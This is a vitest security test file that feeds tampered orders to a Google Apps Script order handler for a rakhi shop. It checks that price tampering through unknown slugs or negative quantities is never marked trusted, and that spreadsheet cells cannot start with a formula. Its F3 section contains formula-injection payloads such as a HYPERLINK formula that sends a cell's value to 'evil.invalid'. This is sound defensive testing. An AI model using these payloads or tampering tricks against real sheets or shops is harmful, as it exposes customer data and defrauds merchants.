// SD-1 breaker: hostile orders against the REAL apps-script/Code.gs (Google services stubbed).
// These tests FAIL today; each is named after its finding in work/SD-1/tests/breaker.md.
import { readFileSync } from 'node:fs';
import vm from 'node:vm';
import { describe, expect, it } from 'vitest';

const code = readFileSync(new URL('../apps-script/Code.gs', import.meta.url), 'utf8');

const PRICING = {
  products: [
    { slug: 'cheap', price: 80, discountPercent: 0, status: 'available' },
    { slug: 'dear', price: 319, discountPercent: 0, status: 'available' },
  ],
  coupons: { autoOrderValue: [{ minSubtotal: 500, percentOff: 20 }] },
  shipping: { flat: 0, freeAbove: 0 },
};

/** Load Code.gs in a sandbox. Returns post(order) plus what reached the sheet and the inbox. */
function load() {
  const rows = [];
  const mails = [];
  const sheet = { getLastRow: () => rows.length, appendRow: (v) => rows.push(v) };
  const ctx = vm.createContext({
    PropertiesService: {
      getScriptProperties: () => ({
        getProperty: (k) => ({ NOTIFY_EMAIL: 'owner-inbox', SITE_URL: 'http://site.invalid' })[k] ?? null,
      }),
    },
    SpreadsheetApp: { getActiveSpreadsheet: () => ({ getSheetByName: () => sheet, insertSheet: () => sheet }) },
    MailApp: { sendEmail: (to, subject, body) => mails.push({ to, subject, body }) },
    UrlFetchApp: {
      fetch: (url) => ({
        getResponseCode: () => (url.endsWith('/pricing.json') ? 200 : 500),
        getContentText: () => JSON.stringify(PRICING),
      }),
    },
    ContentService: { MimeType: { JSON: 'json' }, createTextOutput: (text) => ({ text, setMimeType() { return this; } }) },
    Utilities: { formatDate: () => '17 Dec 2026, 10:00 AM' },
    console: { warn() {}, log() {}, error() {} },
  });
  vm.runInContext(code, ctx);
  const post = (o) => JSON.parse(ctx.doPost({ postData: { contents: JSON.stringify(o) } }).text);
  const records = () => {
    const [header = [], ...data] = rows;
    return data.map((r) => Object.fromEntries(header.map((h, i) => [h, r[i]])));
  };
  return { post, records, mails };
}

const order = (over = {}) => ({
  ref: 'TK-1712-0001',
  createdAt: '2026-12-17T04:30:00.000Z',
  items: [{ slug: 'cheap', name: 'Cheap Rakhi', price: 80, qty: 1 }],
  itemCount: 1,
  subtotal: 80,
  coupon: null,
  shipping: 0,
  payable: 80,
  customer: { name: 'UAT Breaker', phone: '9000000001', address: '12 Test Lane, Kothrud', pincode: '411038', note: '' },
  ...over,
});

/** A tampered order is handled safely if it is rejected, or recorded but never as "YES". */
function expectNotTrusted(o) {
  const s = load();
  const res = s.post(o);
  const trusted = s.records().filter((r) => r['Match?'] === 'YES');
  expect({ accepted: res.ok, rowsMarkedYes: trusted.length }).toEqual(expect.objectContaining({ rowsMarkedYes: 0 }));
}

describe('SD-1 F1: a tampered order must never be recorded as "Match? = YES"', () => {
  it('control: an honest order is YES', () => {
    const s = load();
    s.post(order());
    expect(s.records()[0]['Match?']).toBe('YES');
  });

  it('unknown slug items are not silently priced at zero', () => {
    expectNotTrusted(
      order({
        items: [
          { slug: 'cheap', name: 'Cheap Rakhi', price: 80, qty: 1 },
          { slug: 'no-such-slug', name: 'Bhaiya Bhabhi Rakhi Set', price: 319, qty: 10 },
        ],
      }),
    );
  });

  it('an order made only of unknown items with payable 0 is not YES', () => {
    expectNotTrusted(
      order({ items: [{ slug: 'x', name: 'Bhaiya Bhabhi Rakhi Set', price: 319, qty: 10 }], subtotal: 3190, payable: 0 }),
    );
  });

  it('a negative quantity cannot discount the other lines', () => {
    expectNotTrusted(
      order({
        items: [
          { slug: 'dear', name: 'Set', price: 319, qty: 1 },
          { slug: 'cheap', name: 'Cheap Rakhi', price: 80, qty: -3 },
        ],
        subtotal: 79,
        payable: 79,
      }),
    );
  });
});

describe('SD-1 F3: no cell written from the request may start as a formula (LLD-06 safeCell)', () => {
  const f = '=HYPERLINK("http://evil.invalid/?"&J2,"open")';
  const customer = order().customer;
  const cases = {
    Address: order({ customer: { ...customer, address: f } }),
    Note: order({ customer: { ...customer, note: f } }),
    // validateOrder strips non-digits before checking, then writes the raw string.
    Phone: order({ customer: { ...customer, phone: '=HYPERLINK("http://evil.invalid","9000000001")' } }),
    // The Items cell starts with qty, so a string qty reaches the start of the cell.
    Items: order({ items: [{ slug: 'cheap', name: 'Cheap Rakhi', price: 80, qty: f }] }),
    'To Pay (client)': order({ payable: f }),
    'Order Ref': order({ ref: f }),
    'Item Count': order({ itemCount: f }),
    Coupon: order({ coupon: { percentOff: f, discount: 0 } }),
  };
  for (const [column, hostile] of Object.entries(cases)) {
    it(`column "${column}" is stored as text`, () => {
      const s = load();
      s.post(hostile);
      // Rejecting the order is also safe.
      for (const r of s.records()) expect(String(r[column])).not.toMatch(/^=/);
    });
  }
});
